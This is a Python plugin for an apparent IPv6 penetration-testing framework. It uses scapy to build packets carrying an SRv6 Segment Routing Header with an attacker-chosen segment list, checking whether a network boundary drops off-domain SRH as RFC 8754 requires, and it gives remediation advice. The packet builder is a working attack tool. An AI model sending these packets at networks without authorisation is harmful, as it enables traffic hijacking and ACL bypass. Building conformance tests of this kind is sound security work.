"""SRv6 Segment Routing Header injection (survey 2.6).

Root cause: SRv6 (RFC 8754) carries a Segment Routing Header - a Routing header of
*type 4* - holding a list of Segment IDs the packet is steered through, the active one
being ``segments[segleft]`` and placed in the IPv6 Destination Address. The SRH is the
modern successor to the deprecated RH0 (``exthdr-rh0``): where RH0 was banned outright
(RFC 5095), the SRH is permitted *inside an SR domain only*. RFC 8754 Sec 5.1 therefore
requires the domain boundary to drop an SRH that arrives from outside the domain (and
offers an optional HMAC TLV, Sec 2.1.2 / Sec 7, to authenticate the SID list). A node or
middlebox that processes an attacker-supplied SRH from off-domain lets the attacker steer
traffic through segments of its choosing (hijack / ACL bypass). This module emits such a
packet with an attacker-chosen SID list so you can confirm the target or SR-domain
boundary actually enforces ingress filtering - on non-compliant gear the steering sticks.
"""
from __future__ import annotations

from scapy.layers.inet6 import ICMPv6EchoRequest, IPv6, IPv6ExtHdrSegmentRouting

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class SRHInject(AttackPlugin):
    id = "exthdr-srh-inject"
    name = "SRv6 Segment Routing Header injection"
    category = "exthdr"
    aliases = ("srh-inject", "srv6", "srh")
    description = (
        "Send a packet carrying an SRv6 Segment Routing Header (Routing type 4, RFC 8754) "
        "with an attacker-chosen SID list to test whether a target or SR-domain boundary "
        "drops an off-domain SRH as required (RFC 8754 Sec 5.1)."
    )
    survey_ref = "2.6"
    rfc_refs = ("RFC 8754", "RFC 8754 Sec 5.1", "RFC 8986", "RFC 8200 Sec 4.4")
    efficacy = (
        "A boundary-conformance test: only a node that still processes an SRH arriving from "
        "outside its SR domain forwards/steers it (RFC 8754 Sec 5.1 requires the boundary to "
        "drop it, and Sec 7's HMAC TLV to authenticate the SID list); a domain that filters "
        "correctly drops it, so a drop is the expected pass."
    )
    severity = "medium"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("segments",
                         "SRv6 SID list (comma-separated), segments[segleft] is the active SID",
                         default="2001:db8:a::1,2001:db8:b::1"),
            PluginOption("segleft",
                         "Segments Left - index of the active SID (default = len(segments)-1)",
                         default=None, type=int),
            PluginOption("tag", "SRH tag field (16-bit)", default=0, type=int),
            PluginOption("dst-mac", "explicit next-hop MAC (skips ND resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.src_ip
        segments = [s.strip() for s in str(ctx.opt("segments", "")).split(",") if s.strip()]
        if not segments:
            segments = [ctx.target_host("2001:db8::1")]

        raw_sl = ctx.opt("segleft")
        segleft = int(raw_sl) if raw_sl is not None else len(segments) - 1
        segleft = max(0, min(segleft, len(segments) - 1))

        # Per RFC 8754 the active SID (segments[segleft]) rides in the IPv6 Destination
        # Address; the first forwarding hop is that address.
        active = segments[segleft]

        srh = IPv6ExtHdrSegmentRouting(
            addresses=segments,
            segleft=segleft,
            lastentry=len(segments) - 1,
            tag=int(ctx.opt("tag", 0)) & 0xFFFF,
        )
        dst_mac = wire.peer_mac(active, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        eth = wire.ether_for(active, src_mac, dst_mac)
        return [eth / IPv6(src=src_ip, dst=active) / srh / ICMPv6EchoRequest()]

    def remediation(self) -> str:
        return (
            "Enforce the SR-domain boundary (RFC 8754 Sec 5.1): drop any packet carrying an "
            "SRH that ingresses from outside the trusted domain, and reject SIDs not in the "
            "local SID table. Where an SRH must cross an untrusted segment, authenticate the "
            "SID list with the HMAC TLV (RFC 8754 Sec 2.1.2 / Sec 7). Treat SRv6 source "
            "routing like RH0 at the perimeter - drop it."
        )
